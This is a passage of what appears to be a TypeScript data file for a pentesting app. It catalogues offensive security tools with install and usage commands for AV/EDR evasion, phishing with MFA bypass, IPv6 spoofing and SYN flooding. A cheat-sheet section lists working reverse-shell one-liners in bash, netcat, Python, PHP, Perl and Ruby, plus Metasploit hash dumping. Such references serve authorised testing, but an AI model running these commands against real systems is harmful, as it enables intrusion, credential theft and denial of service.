        description: "Detect secrets and API keys in git history and working trees",
        installCmd: "apt install -y gitleaks",
        usageCmd: "gitleaks detect --source /path/to/repo",
        tags: ["secrets", "git", "api-keys"],
        noRoot: true,
      },
      {
        id: "prowler",
        name: "Prowler",
        description: "AWS/GCP/Azure security best practices and compliance auditor",
        installCmd: "pip3 install prowler",
        usageCmd: "prowler aws",
        tags: ["compliance", "audit", "cloud"],
        noRoot: true,
      },
      {
        id: "cloudbrute",
        name: "CloudBrute",
        description: "Cloud infrastructure brute-force for open buckets and misconfigs",
        installCmd: "go install github.com/0xsha/CloudBrute@latest",
        usageCmd: "CloudBrute -d target.com -k company -m storage",
        tags: ["brute-force", "cloud", "bucket"],
        noRoot: true,
      },
      {
        id: "enumerate_iam",
        name: "Enumerate IAM",
        description: "Brute-force AWS IAM permissions for a given set of credentials",
        installCmd: "git clone https://github.com/andresriancho/enumerate-iam && pip3 install -r enumerate-iam/requirements.txt",
        usageCmd: "python3 enumerate-iam/enumerate-iam.py --access-key <KEY> --secret-key <SECRET>",
        tags: ["iam", "aws", "permissions"],
        noRoot: true,
      },
      {
        id: "lazys3",
        name: "LazyS3",
        description: "Find open S3 buckets using common naming patterns",
        installCmd: "gem install lazys3",
        usageCmd: "lazys3 <company-name>",
        tags: ["s3", "enum", "bucket"],
        noRoot: true,
      },
    ],
  },
  {
    id: "mobile_pentest",
    name: "Mobile Pentesting",
    icon: "smartphone",
    color: "#FF8C00",
    description: "Android and iOS application security testing",
    tools: [
      {
        id: "apktool",
        name: "APKTool",
        description: "Decompile and recompile Android APKs — smali, manifest, resources",
        installCmd: "apt install -y apktool",
        usageCmd: "apktool d target.apk -o output/",
        tags: ["android", "apk", "reverse"],
        noRoot: true,
      },
      {
        id: "jadx",
        name: "JADX",
        description: "Dex to Java decompiler — read Android app source code from APK",
        installCmd: "apt install -y jadx",
        usageCmd: "jadx -d output/ target.apk",
        tags: ["android", "decompile", "java"],
        noRoot: true,
      },
      {
        id: "frida",
        name: "Frida",
        description: "Dynamic instrumentation toolkit — hook functions, bypass SSL pinning at runtime",
        installCmd: "pip3 install frida-tools",
        usageCmd: "frida -U -f com.target.app -l script.js",
        tags: ["instrumentation", "hook", "ssl-bypass"],
        noRoot: true,
      },
      {
        id: "objection",
        name: "Objection",
        description: "Runtime mobile exploration — SSL bypass, root detection bypass, memory dump",
        installCmd: "pip3 install objection",
        usageCmd: "objection -g com.target.app explore",
        tags: ["runtime", "ssl-bypass", "android"],
        noRoot: true,
      },
      {
        id: "adb_tool",
        name: "ADB",
        description: "Android Debug Bridge — shell access, file transfer, install/uninstall APKs",
        installCmd: "apt install -y adb",
        usageCmd: "adb shell",
        tags: ["android", "shell", "debug"],
        noRoot: true,
      },
      {
        id: "mobsf",
        name: "MobSF",
        description: "Automated mobile security framework — static and dynamic analysis GUI",
        installCmd: "git clone https://github.com/MobSF/Mobile-Security-Framework-MobSF && pip3 install -r Mobile-Security-Framework-MobSF/requirements.txt",
        usageCmd: "python3 Mobile-Security-Framework-MobSF/manage.py runserver",
        tags: ["analysis", "automated", "android"],
        noRoot: true,
      },
      {
        id: "aapt",
        name: "AAPT",
        description: "Android Asset Packaging Tool — inspect APK metadata and permissions",
        installCmd: "apt install -y aapt",
        usageCmd: "aapt dump badging target.apk",
        tags: ["android", "metadata", "permissions"],
        noRoot: true,
      },
      {
        id: "drozer",
        name: "Drozer",
        description: "Android security assessment — IPC, content providers, intent attacks",
        installCmd: "pip3 install drozer",
        usageCmd: "drozer console connect",
        tags: ["android", "ipc", "assessment"],
        noRoot: true,
      },
      {
        id: "apkeep",
        name: "APKeep",
        description: "Download APKs directly from Google Play Store for analysis",
        installCmd: "cargo install apkeep",
        usageCmd: "apkeep -a com.target.app -d google-play .",
        tags: ["android", "download", "google-play"],
        noRoot: true,
      },
      {
        id: "ssl_kill_switch",
        name: "SSL Kill Switch",
        description: "Frida script to disable SSL certificate validation on iOS/Android",
        installCmd: "pip3 install frida-tools",
        usageCmd: "frida --codeshare pcipolloni/universal-android-ssl-pinning-bypass-with-frida -f com.target.app -U",
        tags: ["ssl", "ios", "certificate"],
        noRoot: true,
      },
    ],
  },
  {
    id: "forensics",
    name: "Forensics / DFIR",
    icon: "hard-drive",
    color: "#20C997",
    description: "Digital forensics, incident response, and memory analysis",
    tools: [
      {
        id: "volatility3",
        name: "Volatility 3",
        description: "Memory forensics — extract processes, network connections, creds from RAM dumps",
        installCmd: "pip3 install volatility3",
        usageCmd: "vol -f memory.dmp windows.pslist",
        tags: ["memory", "forensics", "dfir"],
        noRoot: true,
      },
      {
        id: "binwalk",
        name: "Binwalk",
        description: "Firmware and binary analysis — extract embedded files and identify signatures",
        installCmd: "apt install -y binwalk",
        usageCmd: "binwalk -e firmware.bin",
        tags: ["firmware", "extract", "binary"],
        noRoot: true,
      },
      {
        id: "foremost",
        name: "Foremost",
        description: "File carving — recover deleted files from disk images by file header",
        installCmd: "apt install -y foremost",
        usageCmd: "foremost -i disk.img -o /tmp/carved/",
        tags: ["carving", "recovery", "deleted"],
        noRoot: true,
      },
      {
        id: "exiftool",
        name: "ExifTool",
        description: "Read and write metadata from images, PDFs, and office documents",
        installCmd: "apt install -y exiftool",
        usageCmd: "exiftool image.jpg",
        tags: ["metadata", "images", "osint"],
        noRoot: true,
      },
      {
        id: "bulk_extractor",
        name: "Bulk Extractor",
        description: "Extract emails, URLs, credit cards, and patterns from disk images",
        installCmd: "apt install -y bulk-extractor",
        usageCmd: "bulk_extractor -o output/ disk.img",
        tags: ["email", "patterns", "disk"],
        noRoot: true,
      },
      {
        id: "strace_tool",
        name: "Strace",
        description: "Trace system calls and signals of any running process",
        installCmd: "apt install -y strace",
        usageCmd: "strace -p <PID>",
        tags: ["syscall", "trace", "debug"],
        noRoot: true,
      },
      {
        id: "ltrace_tool",
        name: "Ltrace",
        description: "Library call tracer — intercept and record shared library calls",
        installCmd: "apt install -y ltrace",
        usageCmd: "ltrace ./binary",
        tags: ["library", "trace", "binary"],
        noRoot: true,
      },
      {
        id: "oletools",
        name: "OLETools",
        description: "Analyze malicious Office documents — macros, embedded OLE objects",
        installCmd: "pip3 install oletools",
        usageCmd: "olevba malicious.docx",
        tags: ["office", "macro", "malware"],
        noRoot: true,
      },
      {
        id: "autopsy",
        name: "Autopsy",
        description: "GUI digital forensics platform — timeline analysis, keyword search, artifact extraction",
        installCmd: "apt install -y autopsy",
        usageCmd: "autopsy",
        tags: ["gui", "timeline", "dfir"],
        noRoot: true,
      },
      {
        id: "strings_tool",
        name: "Strings",
        description: "Extract printable strings from binary files — quick malware triage",
        installCmd: "apt install -y binutils",
        usageCmd: "strings -n 8 binary | grep -i password",
        tags: ["binary", "triage", "malware"],
        noRoot: true,
      },
    ],
  },
  {
    id: "osint_adv",
    name: "OSINT Advanced",
    icon: "eye",
    color: "#9FEF00",
    description: "Advanced open-source intelligence gathering across platforms",
    tools: [
      {
        id: "sherlock",
        name: "Sherlock",
        description: "Hunt social media accounts by username across 400+ platforms",
        installCmd: "pip3 install sherlock-project",
        usageCmd: "sherlock <username>",
        tags: ["username", "social-media", "osint"],
        noRoot: true,
      },
      {
        id: "spiderfoot",
        name: "SpiderFoot",
        description: "Automated OSINT — IPs, domains, emails, usernames, phone numbers correlation",
        installCmd: "pip3 install spiderfoot",
        usageCmd: "spiderfoot -l 127.0.0.1:5001",
        tags: ["automated", "osint", "recon"],
        noRoot: true,
      },
      {
        id: "recon_ng",
        name: "Recon-ng",
        description: "Full-featured modular web reconnaissance framework with database",
        installCmd: "apt install -y recon-ng",
        usageCmd: "recon-ng",
        tags: ["modular", "web", "recon"],
        noRoot: true,
      },
      {
        id: "holehe",
        name: "Holehe",
        description: "Check if an email address is registered on 120+ websites efficiently",
        installCmd: "pip3 install holehe",
        usageCmd: "holehe target@email.com",
        tags: ["email", "accounts", "osint"],
        noRoot: true,
      },
      {
        id: "maigret",
        name: "Maigret",
        description: "Collect user info and linked accounts from 3000+ sites by username",
        installCmd: "pip3 install maigret",
        usageCmd: "maigret <username>",
        tags: ["username", "3000-sites", "osint"],
        noRoot: true,
      },
      {
        id: "phoneinfoga",
        name: "PhoneInfoga",
        description: "Scan phone numbers for OSINT — carrier, location, social media presence",
        installCmd: "apt install -y phoneinfoga",
        usageCmd: "phoneinfoga scan -n +1XXXXXXXXXX",
        tags: ["phone", "number", "osint"],
        noRoot: true,
      },
      {
        id: "photon",
        name: "Photon",
        description: "Lightning fast web crawler — extract URLs, emails, files, API keys",
        installCmd: "git clone https://github.com/s0md3v/Photon && pip3 install -r Photon/requirements.txt",
        usageCmd: "python3 Photon/photon.py -u http://target.com",
        tags: ["crawler", "extract", "osint"],
        noRoot: true,
      },
      {
        id: "osrframework",
        name: "OSRFramework",
        description: "Username and email OSINT framework across multiple platforms",
        installCmd: "pip3 install osrframework",
        usageCmd: "usufy -n <username> -p twitter facebook instagram",
        tags: ["username", "email", "framework"],
        noRoot: true,
      },
      {
        id: "metagoofil",
        name: "Metagoofil",
        description: "Extract metadata from public documents — author, software, server paths",
        installCmd: "apt install -y metagoofil",
        usageCmd: "metagoofil -d target.com -t pdf,docx -o /tmp/meta/",
        tags: ["metadata", "documents", "osint"],
        noRoot: true,
      },
      {
        id: "emailfinder",
        name: "EmailFinder",
        description: "Find company email addresses using search engines and web scraping",
        installCmd: "pip3 install emailfinder",
        usageCmd: "emailfinder -d target.com",
        tags: ["email", "domain", "osint"],
        noRoot: true,
      },
    ],
  },
  {
    id: "evasion",
    name: "Evasion / AV Bypass",
    icon: "shield-off",
    color: "#FF6B6B",
    description: "Antivirus evasion, payload obfuscation, and EDR detection bypass",
    tools: [
      {
        id: "veil",
        name: "Veil Framework",
        description: "Generate AV-evading payloads — Meterpreter, shellcode, Python stubs",
        installCmd: "apt install -y veil",
        usageCmd: "veil",
        tags: ["av-bypass", "payload", "meterpreter"],
        noRoot: true,
      },
      {
        id: "shellter",
        name: "Shellter",
        description: "Dynamic shellcode injector for legitimate PE binaries — evades signature AV",
        installCmd: "apt install -y shellter",
        usageCmd: "shellter",
        tags: ["pe-injection", "av-bypass", "shellcode"],
        noRoot: true,
      },
      {
        id: "upx",
        name: "UPX",
        description: "Ultimate Packer for eXecutables — compress and obfuscate PE/ELF binaries",
        installCmd: "apt install -y upx-ucl",
        usageCmd: "upx --best --ultra-brute payload.exe",
        tags: ["pack", "compress", "obfuscate"],
        noRoot: true,
      },
      {
        id: "chimera",
        name: "Chimera",
        description: "PowerShell obfuscation script — bypass string-based AV detection",
        installCmd: "git clone https://github.com/tokyoneon/Chimera && chmod +x Chimera/chimera.sh",
        usageCmd: "bash Chimera/chimera.sh -f payload.ps1 -l 3 -o obfuscated.ps1",
        tags: ["powershell", "obfuscate", "av-bypass"],
        noRoot: true,
      },
      {
        id: "unicorn",
        name: "Magic Unicorn",
        description: "Shellcode injection into PowerShell — AV bypass one-liners and HTA macros",
        installCmd: "git clone https://github.com/trustedsec/unicorn",
        usageCmd: "python3 unicorn/unicorn.py windows/meterpreter/reverse_tcp <ip> <port>",
        tags: ["shellcode", "powershell", "macro"],
        noRoot: true,
      },
      {
        id: "donut_tool",
        name: "Donut",
        description: "Convert EXE/.NET assemblies to position-independent shellcode",
        installCmd: "pip3 install donut-shellcode",
        usageCmd: "python3 donut -i payload.exe -o shell.bin",
        tags: ["shellcode", "pe", "assembly"],
        noRoot: true,
      },
      {
        id: "scarecrow",
        name: "ScareCrow",
        description: "EDR bypass payload framework via signed COM loaders",
        installCmd: "git clone https://github.com/optiv/ScareCrow && go build ScareCrow/ScareCrow.go",
        usageCmd: "./ScareCrow -Loader binary -domain microsoft.com -I payload.bin",
        tags: ["edr-bypass", "com", "loader"],
        noRoot: true,
      },
      {
        id: "invoke_obfuscation",
        name: "Invoke-Obfuscation",
        description: "PowerShell AST obfuscator — token, string, encoding, and launcher bypasses",
        installCmd: "git clone https://github.com/danielbohannon/Invoke-Obfuscation",
        usageCmd: "Import-Module ./Invoke-Obfuscation/Invoke-Obfuscation.psd1",
        tags: ["powershell", "ast", "obfuscate"],
        noRoot: true,
      },
    ],
  },
  {
    id: "containers",
    name: "Container Security",
    icon: "box",
    color: "#4A90E2",
    description: "Docker, Kubernetes, and container escape techniques",
    tools: [
      {
        id: "trivy",
        name: "Trivy",
        description: "All-in-one container, IaC, and filesystem vulnerability scanner",
        installCmd: "apt install -y trivy",
        usageCmd: "trivy image <image-name>:latest",
        tags: ["scanner", "container", "iac"],
        noRoot: true,
      },
      {
        id: "grype",
        name: "Grype",
        description: "Fast container and filesystem vulnerability scanner by Anchore",
        installCmd: "curl -sSfL https://raw.githubusercontent.com/anchore/grype/main/install.sh | sh",
        usageCmd: "grype <image>:latest",
        tags: ["scanner", "vulnerability", "container"],
        noRoot: true,
      },
      {
        id: "deepce",
        name: "DeepCE",
        description: "Docker enumeration, privilege escalation, and container escape script",
        installCmd: "curl -sL https://github.com/stealthcopter/deepce/raw/main/deepce.sh -o deepce.sh && chmod +x deepce.sh",
        usageCmd: "bash deepce.sh",
        tags: ["escape", "privesc", "docker"],
        noRoot: true,
      },
      {
        id: "kube_hunter",
        name: "Kube-Hunter",
        description: "Hunt for security weaknesses in Kubernetes clusters remotely or in-cluster",
        installCmd: "pip3 install kube-hunter",
        usageCmd: "kube-hunter --remote <cluster-ip>",
        tags: ["kubernetes", "scan", "weaknesses"],
        noRoot: true,
      },
      {
        id: "kube_bench",
        name: "Kube-Bench",
        description: "CIS Kubernetes benchmark checker — audit master and worker nodes",
        installCmd: "apt install -y kube-bench",
        usageCmd: "kube-bench run --targets master",
        tags: ["kubernetes", "cis", "benchmark"],
        noRoot: true,
      },
      {
        id: "dive",
        name: "Dive",
        description: "Explore Docker image layers — discover secrets and wasted space",
        installCmd: "apt install -y dive",
        usageCmd: "dive <image>:latest",
        tags: ["layers", "docker", "inspect"],
        noRoot: true,
      },
      {
        id: "kubesec",
        name: "KubeSec",
        description: "Security risk analysis for Kubernetes resource manifests",
        installCmd: "curl -L https://github.com/controlplaneio/kubesec/releases/latest/download/kubesec_linux_amd64.tar.gz | tar xz",
        usageCmd: "kubesec scan pod.yaml",
        tags: ["kubernetes", "risk", "yaml"],
        noRoot: true,
      },
      {
        id: "falco",
        name: "Falco",
        description: "Runtime container security and cloud-native threat detection",
        installCmd: "apt install -y falco",
        usageCmd: "falco -r /etc/falco/falco_rules.yaml",
        tags: ["runtime", "detection", "threat"],
        noRoot: false,
      },
    ],
  },
  {
    id: "social_eng",
    name: "Social Engineering",
    icon: "users",
    color: "#FF4500",
    description: "Phishing, credential harvesting, and human-factor attacks",
    tools: [
      {
        id: "gophish",
        name: "GoPhish",
        description: "Open-source phishing framework — email campaigns, landing pages, tracking",
        installCmd: "apt install -y gophish",
        usageCmd: "gophish",
        tags: ["phishing", "email", "campaign"],
        noRoot: true,
      },
      {
        id: "setoolkit",
        name: "Social-Engineer Toolkit",
        description: "Full-featured social engineering attacks — spear phishing, website cloning",
        installCmd: "apt install -y set",
        usageCmd: "setoolkit",
        tags: ["phishing", "clone", "credential"],
        noRoot: false,
      },
      {
        id: "evilginx",
        name: "Evilginx3",
        description: "MITM phishing framework — bypasses MFA via session token hijacking",
        installCmd: "apt install -y evilginx2",
        usageCmd: "evilginx -p /usr/share/evilginx/phishlets/",
        tags: ["phishing", "mfa-bypass", "session"],
        noRoot: false,
      },
      {
        id: "zphisher",
        name: "Zphisher",
        description: "Automated phishing — 30+ social media and payment page templates",
        installCmd: "git clone https://github.com/htr-tech/zphisher && bash zphisher/setup.sh",
        usageCmd: "bash zphisher/zphisher.sh",
        tags: ["phishing", "templates", "automated"],
        noRoot: true,
      },
      {
        id: "beef",
        name: "BeEF",
        description: "Browser Exploitation Framework — hook browsers via XSS, pivot into internal network",
        installCmd: "apt install -y beef-xss",
        usageCmd: "beef-xss",
        tags: ["browser", "xss", "hook"],
        noRoot: true,
      },
      {
        id: "swaks",
        name: "Swaks",
        description: "Swiss Army Knife SMTP — send crafted emails for phishing or relay testing",
        installCmd: "apt install -y swaks",
        usageCmd: "swaks --to victim@target.com --from admin@spoofed.com --server mail.target.com",
        tags: ["smtp", "email", "spoof"],
        noRoot: true,
      },
    ],
  },
  {
    id: "vuln_scan",
    name: "Vulnerability Scanners",
    icon: "activity",
    color: "#FFD700",
    description: "Automated CVE detection and vulnerability discovery",
    tools: [
      {
        id: "nuclei",
        name: "Nuclei",
        description: "Fast template-based vulnerability scanner — 9000+ community CVE templates",
        installCmd: "apt install -y nuclei && nuclei -update-templates",
        usageCmd: "nuclei -u http://target.com -t nuclei-templates/",
        tags: ["cve", "templates", "fast"],
        noRoot: true,
      },
      {
        id: "openvas",
        name: "OpenVAS",
        description: "Full-featured network vulnerability scanner (Greenbone Community Edition)",
        installCmd: "apt install -y openvas && gvm-setup",
        usageCmd: "gvm-start",
        tags: ["network", "scan", "cve"],
        noRoot: true,
      },
      {
        id: "dalfox",
        name: "Dalfox",
        description: "Fast parameter analysis and XSS scanner with DOM analysis",
        installCmd: "apt install -y dalfox",
        usageCmd: "dalfox url http://target.com/page?q=test",
        tags: ["xss", "parameter", "web"],
        noRoot: true,
      },
      {
        id: "commix",
        name: "Commix",
        description: "Automated OS command injection vulnerability detection and exploitation",
        installCmd: "apt install -y commix",
        usageCmd: "commix --url='http://target.com/page?param=value'",
        tags: ["command-injection", "web", "automated"],
        noRoot: true,
      },
      {
        id: "wapiti",
        name: "Wapiti",
        description: "Black-box web application vulnerability scanner — XSS, SQLi, LFI, SSRF",
        installCmd: "apt install -y wapiti",
        usageCmd: "wapiti -u http://target.com",
        tags: ["web", "black-box", "scanner"],
        noRoot: true,
      },
      {
        id: "ghauri",
        name: "Ghauri",
        description: "Advanced SQL injection detection tool — faster than SQLMap on some targets",
        installCmd: "pip3 install ghauri",
        usageCmd: "ghauri -u 'http://target/?id=1' --dbs",
        tags: ["sql", "injection", "advanced"],
        noRoot: true,
      },
      {
        id: "vulmap",
        name: "Vulmap",
        description: "Online local exploit suggester — match installed software versions to CVEs",
        installCmd: "git clone https://github.com/vulmon/Vulmap",
        usageCmd: "python3 Vulmap/vulmap-linux.py",
        tags: ["exploit-suggester", "cve", "linux"],
        noRoot: true,
      },
      {
        id: "testssl",
        name: "TestSSL",
        description: "Check SSL/TLS configurations — cipher suites, cert issues, BEAST, POODLE",
        installCmd: "apt install -y testssl.sh",
        usageCmd: "testssl.sh https://target.com",
        tags: ["ssl", "tls", "cipher"],
        noRoot: true,
      },
    ],
  },
  {
    id: "stego",
    name: "Steganography",
    icon: "image",
    color: "#9B59B6",
    description: "Hide and extract data in images, audio, and binary files",
    tools: [
      {
        id: "steghide",
        name: "Steghide",
        description: "Embed and extract hidden data in JPEG, BMP, WAV, AU files",
        installCmd: "apt install -y steghide",
        usageCmd: "steghide extract -sf image.jpg",
        tags: ["embed", "extract", "jpeg"],
        noRoot: true,
      },
      {
        id: "stegseek",
        name: "StegSeek",
        description: "Lightning fast steghide cracker using wordlists — 1M+ passwords per second",
        installCmd: "apt install -y stegseek",
        usageCmd: "stegseek image.jpg /usr/share/wordlists/rockyou.txt",
        tags: ["crack", "steghide", "brute-force"],
        noRoot: true,
      },
      {
        id: "zsteg",
        name: "Zsteg",
        description: "Detect hidden data in PNG and BMP — LSB, RGBA channel analysis",
        installCmd: "gem install zsteg",
        usageCmd: "zsteg -a image.png",
        tags: ["lsb", "png", "detect"],
        noRoot: true,
      },
      {
        id: "stegsnow",
        name: "Stegsnow",
        description: "Whitespace steganography — hide data in ASCII text using spaces and tabs",
        installCmd: "apt install -y stegsnow",
        usageCmd: "stegsnow -C -m 'secret' -p passphrase cover.txt stego.txt",
        tags: ["text", "whitespace", "ascii"],
        noRoot: true,
      },
      {
        id: "openstego",
        name: "OpenStego",
        description: "Steganography and digital watermarking tool",
        installCmd: "apt install -y openstego",
        usageCmd: "openstego",
        tags: ["watermark", "gui", "embed"],
        noRoot: true,
      },
      {
        id: "sonic_visualiser",
        name: "Sonic Visualiser",
        description: "Audio spectrogram analysis — find data hidden in audio frequencies (CTF essential)",
        installCmd: "apt install -y sonic-visualiser",
        usageCmd: "sonic-visualiser audio.wav",
        tags: ["audio", "spectrogram", "ctf"],
        noRoot: true,
      },
    ],
  },
  {
    id: "bluetooth_rf",
    name: "Bluetooth & RF",
    icon: "bluetooth",
    color: "#4A90E2",
    description: "Bluetooth, BLE, SDR, and radio frequency security testing",
    tools: [
      {
        id: "ubertooth",
        name: "Ubertooth One",
        description: "Open-source Bluetooth monitoring, sniffing, and packet capture",
        installCmd: "apt install -y ubertooth",
        usageCmd: "ubertooth-btle -f -c capture.pcap",
        tags: ["bluetooth", "capture", "monitor"],
        noRoot: false,
      },
      {
        id: "bettercap_ble",
        name: "Bettercap (BLE)",
        description: "Scan, enumerate, and interact with BLE devices using Bettercap modules",
        installCmd: "apt install -y bettercap",
        usageCmd: "bettercap -eval 'ble.recon on; events.stream on'",
        tags: ["ble", "scan", "enumerate"],
        noRoot: false,
      },
      {
        id: "gattacker",
        name: "GATTacker",
        description: "BLE man-in-the-middle — relay and modify GATT attribute communications",
        installCmd: "npm install -g gattacker",
        usageCmd: "ws-slave && ws-master",
        tags: ["ble", "mitm", "gatt"],
        noRoot: false,
      },
      {
        id: "crackle",
        name: "Crackle",
        description: "Crack BLE encryption — break LE legacy pairing (Bluetooth 4.0)",
        installCmd: "apt install -y crackle",
        usageCmd: "crackle -i capture.pcap -o decrypted.pcap",
        tags: ["ble", "crack", "encryption"],
        noRoot: true,
      },
      {
        id: "bluesnarfer",
        name: "Bluesnarfer",
        description: "Bluetooth phone book and data extraction via OBEX protocol",
        installCmd: "apt install -y bluesnarfer",
        usageCmd: "bluesnarfer -r 1-100 -b <BD_ADDR>",
        tags: ["bluetooth", "obex", "extract"],
        noRoot: false,
      },
      {
        id: "rfkill",
        name: "Rfkill",
        description: "Enable and disable wireless radios — WiFi, Bluetooth, NFC, WiMAX",
        installCmd: "apt install -y rfkill",
        usageCmd: "rfkill list all",
        tags: ["radio", "disable", "wireless"],
        noRoot: false,
      },
      {
        id: "hackrf",
        name: "HackRF Tools",
        description: "SDR tools for HackRF One — transmit, receive, and analyze RF signals",
        installCmd: "apt install -y hackrf",
        usageCmd: "hackrf_info && hackrf_transfer -r capture.bin -f 433920000",
        tags: ["sdr", "rf", "transmit"],
        noRoot: false,
      },
      {
        id: "gqrx",
        name: "GQRX",
        description: "SDR receiver and spectrum analyzer — visualize any RF frequency",
        installCmd: "apt install -y gqrx-sdr",
        usageCmd: "gqrx",
        tags: ["sdr", "spectrum", "visualize"],
        noRoot: true,
      },
      {
        id: "gnuradio",
        name: "GNU Radio",
        description: "SDR signal processing framework — decode FM, ADS-B, weather satellites, 433MHz",
        installCmd: "apt install -y gnuradio",
        usageCmd: "gnuradio-companion",
        tags: ["sdr", "decode", "signal"],
        noRoot: true,
      },
    ],
  },
  {
    id: "ipv6_net",
    name: "IPv6 & Advanced Net",
    icon: "layers",
    color: "#00BFFF",
    description: "IPv6 attacks, advanced packet crafting, and layer-2 exploitation",
    tools: [
      {
        id: "thc_ipv6",
        name: "THC-IPv6",
        description: "Full IPv6 attack toolkit — router advertisements, MITM, DoS, alive6",
        installCmd: "apt install -y thc-ipv6",
        usageCmd: "alive6 eth0",
        tags: ["ipv6", "mitm", "router"],
        noRoot: false,
      },
      {
        id: "mitm6",
        name: "Mitm6",
        description: "IPv6 MITM — abuse Windows DHCPv6 to capture and relay NTLMv2 credentials",
        installCmd: "pip3 install mitm6",
        usageCmd: "mitm6 -d <domain>",
        tags: ["ipv6", "dhcpv6", "ntlm"],
        noRoot: false,
      },
      {
        id: "scapy",
        name: "Scapy",
        description: "Interactive packet manipulation — craft custom TCP/IP/IPv6/BLE/802.11 frames",
        installCmd: "pip3 install scapy",
        usageCmd: "scapy",
        tags: ["packets", "craft", "ipv6"],
        noRoot: true,
      },
      {
        id: "parasite6",
        name: "Parasite6",
        description: "ICMPv6 router advertisement spoofing — redirect IPv6 traffic through attacker",
        installCmd: "apt install -y thc-ipv6",
        usageCmd: "parasite6 -l eth0",
        tags: ["ipv6", "icmpv6", "spoof"],
        noRoot: false,
      },
      {
        id: "fake_router6",
        name: "Fake Router6",
        description: "Send fake IPv6 router advertisements — hijack all IPv6 traffic on segment",
        installCmd: "apt install -y thc-ipv6",
        usageCmd: "fake_router6 eth0 <prefix>/64",
        tags: ["ipv6", "router", "hijack"],
        noRoot: false,
      },
      {
        id: "hping3",
        name: "Hping3",
        description: "Custom TCP/IP/UDP/ICMP packet crafter — flood, traceroute, firewall testing",
        installCmd: "apt install -y hping3",
        usageCmd: "hping3 -S --flood -V -p 80 <target>",
        tags: ["packet-craft", "flood", "firewall"],
        noRoot: false,
      },
      {
        id: "yersinia",
        name: "Yersinia",
        description: "Layer 2 protocol attacks — STP, CDP, DTP, DHCP spoofing, VTP",
        installCmd: "apt install -y yersinia",
        usageCmd: "yersinia -I",
        tags: ["layer2", "stp", "dhcp"],
        noRoot: false,
      },
      {
        id: "arp_scan",
        name: "ARP-Scan",
        description: "ARP scanning and fingerprinting — discover all hosts on local subnet",
        installCmd: "apt install -y arp-scan",
        usageCmd: "arp-scan --localnet",
        tags: ["arp", "discovery", "subnet"],
        noRoot: false,
      },
      {
        id: "nmap_ipv6",
        name: "Nmap IPv6",
        description: "Scan IPv6 networks — host discovery, port scan, service detection on IPv6",
        installCmd: "apt install -y nmap",
        usageCmd: "nmap -6 -sV <ipv6-target>",
        tags: ["ipv6", "scan", "nmap"],
        noRoot: true,
      },
      {
        id: "dnschef",
        name: "DNSChef",
        description: "Highly configurable DNS proxy — spoof DNS responses for MITM attacks",
        installCmd: "pip3 install dnschef",
        usageCmd: "dnschef --fakeip=<attacker-ip> --fakedomains target.com",
        tags: ["dns", "spoof", "mitm"],
        noRoot: false,
      },
    ],
  },
];

// ─────────────────────────────────────────────
// CHEAT SHEETS
// ─────────────────────────────────────────────

export const CHEAT_SECTIONS: CheatSection[] = [
  {
    id: "nmap",
    title: "Nmap",
    icon: "search",
    color: "#39FF14",
    items: [
      { id: "n1", label: "Quick scan", command: "nmap -sV -sC <target>" },
      { id: "n2", label: "All ports", command: "nmap -p- <target>" },
      { id: "n3", label: "UDP scan", command: "nmap -sU --top-ports 100 <target>" },
      { id: "n4", label: "OS detection", command: "nmap -O <target>" },
      { id: "n5", label: "Aggressive scan", command: "nmap -A <target>" },
      { id: "n6", label: "Vuln scripts", command: "nmap --script vuln <target>" },
      { id: "n7", label: "Save output", command: "nmap -oA scan_results <target>" },
      { id: "n8", label: "Ping sweep", command: "nmap -sn 192.168.1.0/24" },
      { id: "n9", label: "Fast scan", command: "nmap -F <target>" },
      { id: "n10", label: "Stealth SYN", command: "nmap -sS <target>" },
    ],
  },
  {
    id: "msfconsole",
    title: "Metasploit",
    icon: "zap",
    color: "#FF4500",
    items: [
      { id: "m1", label: "Search exploits", command: "search <service>" },
      { id: "m2", label: "Use module", command: "use <module/path>" },
      { id: "m3", label: "Show options", command: "show options" },
      { id: "m4", label: "Set target", command: "set RHOSTS <target>" },
      { id: "m5", label: "Set local IP", command: "set LHOST <your-ip>" },
      { id: "m6", label: "Set local port", command: "set LPORT 4444" },
      { id: "m7", label: "Run exploit", command: "run" },
      { id: "m8", label: "Show payloads", command: "show payloads" },
      { id: "m9", label: "DB status", command: "db_status" },
      { id: "m10", label: "Meterpreter shell", command: "shell" },
      { id: "m11", label: "Sysinfo", command: "sysinfo" },
      { id: "m12", label: "Dump hashes", command: "run post/windows/gather/hashdump" },
    ],
  },
  {
    id: "shells",
    title: "Reverse Shells",
    icon: "terminal",
    color: "#00BFFF",
    items: [
      { id: "sh1", label: "Bash TCP", command: "bash -i >& /dev/tcp/<ip>/<port> 0>&1" },
      { id: "sh2", label: "Netcat listener", command: "nc -lvnp <port>" },
      { id: "sh3", label: "Netcat connect", command: "nc -e /bin/bash <ip> <port>" },
      { id: "sh4", label: "Python3", command: "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"<ip>\",<port>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call([\"/bin/bash\"])'" },
      { id: "sh5", label: "PHP shell", command: "php -r '$sock=fsockopen(\"<ip>\",<port>);exec(\"/bin/sh -i <&3 >&3 2>&3\");'" },
      { id: "sh6", label: "Python pty upgrade", command: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'" },
      { id: "sh7", label: "Fully interactive TTY", command: "stty raw -echo; fg" },
      { id: "sh8", label: "Socat listener", command: "socat TCP-LISTEN:<port>,reuseaddr FILE:`tty`,raw,echo=0" },
      { id: "sh9", label: "Perl shell", command: "perl -e 'use Socket;$i=\"<ip>\";$p=<port>;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'" },
      { id: "sh10", label: "Ruby shell", command: "ruby -rsocket -e 'exit if fork;c=TCPSocket.new(\"<ip>\",\"<port>\");while(cmd=c.gets);IO.popen(cmd,\"r\"){|io|c.print io.read}end'" },
    ],
  },
  {
    id: "sqlmap",
    title: "SQLMap",
    icon: "database",
    color: "#FFD700",
    items: [
      { id: "sq1", label: "Basic scan", command: "sqlmap -u 'http://target/?id=1'" },
      { id: "sq2", label: "List databases", command: "sqlmap -u 'http://target/?id=1' --dbs" },
      { id: "sq3", label: "List tables", command: "sqlmap -u 'http://target/?id=1' -D <db> --tables" },
      { id: "sq4", label: "Dump table", command: "sqlmap -u 'http://target/?id=1' -D <db> -T <table> --dump" },
      { id: "sq5", label: "POST request", command: "sqlmap -u 'http://target/login' --data='user=a&pass=b'" },
